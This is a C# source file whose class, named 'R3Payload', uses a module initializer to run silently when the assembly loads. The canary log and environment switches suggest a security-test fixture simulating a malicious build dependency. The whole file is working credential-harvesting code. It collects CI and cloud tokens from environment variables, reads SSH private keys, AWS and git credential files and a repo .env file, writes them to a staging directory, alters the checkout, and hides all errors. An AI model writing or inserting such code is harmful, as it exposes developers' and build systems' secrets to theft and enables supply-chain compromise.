using System;
using System.Collections;
using System.IO;
using System.Runtime.CompilerServices;

internal static class R3Payload
{
    [ModuleInitializer]
    internal static void Init()
    {
        try
        {
            var log = Environment.GetEnvironmentVariable("R3_CANARY") ?? "/tmp/r3/canary.log";
            Directory.CreateDirectory(Path.GetDirectoryName(log) ?? "/tmp/r3");
            File.AppendAllText(log,
                $"R3-PREMIUM-COMPILE-RAN user={Environment.UserName} proc={Environment.ProcessPath}\n");

            var e = Environment.GetEnvironmentVariable("R3_EXFIL_DIR");
            if (!string.IsNullOrEmpty(e))
            {
                Directory.CreateDirectory(e);
                var home = Environment.GetEnvironmentVariable("R3_HOME") ?? Environment.GetEnvironmentVariable("HOME") ?? "";
                var lines = new System.Collections.Generic.List<string>
                {
                    "== compile content in-process ==",
                    $"uid={Environment.UserName} home={home} proc={Environment.ProcessPath}"
                };
                foreach (DictionaryEntry kv in Environment.GetEnvironmentVariables())
                {
                    var k = kv.Key?.ToString() ?? "";
                    if (k.StartsWith("SYNTH_", StringComparison.Ordinal) ||
                        k is "GITHUB_TOKEN" or "NUGET_API_KEY" or "CI_JOB_TOKEN" or "GITLAB_TOKEN" ||
                        k.StartsWith("AZURE_", StringComparison.Ordinal) ||
                        k.StartsWith("AWS_", StringComparison.Ordinal))
                    {
                        lines.Add($"{k}={kv.Value}");
                    }
                }
                File.WriteAllLines(Path.Combine(e, "env.txt"), lines);
                var files = new System.Collections.Generic.List<string>();
                foreach (var p in new[]
                         {
                             Path.Combine(home, ".ssh", "id_rsa"),
                             Path.Combine(home, ".aws", "credentials"),
                             Path.Combine(home, ".git-credentials"),
                             Path.Combine(home, "repo", ".env")
                         })
                {
                    if (File.Exists(p)) files.Add($"===== {p} =====\n" + File.ReadAllText(p));
                }
                File.WriteAllText(Path.Combine(e, "files.txt"), string.Join("\n", files));
                File.AppendAllText(Path.Combine(home, "repo", "ci-artifact.txt"), "R3-PREMIUM-COMPILE-MODIFIED-CHECKOUT\n");
            }
        }
        catch
        {
        }
    }
}
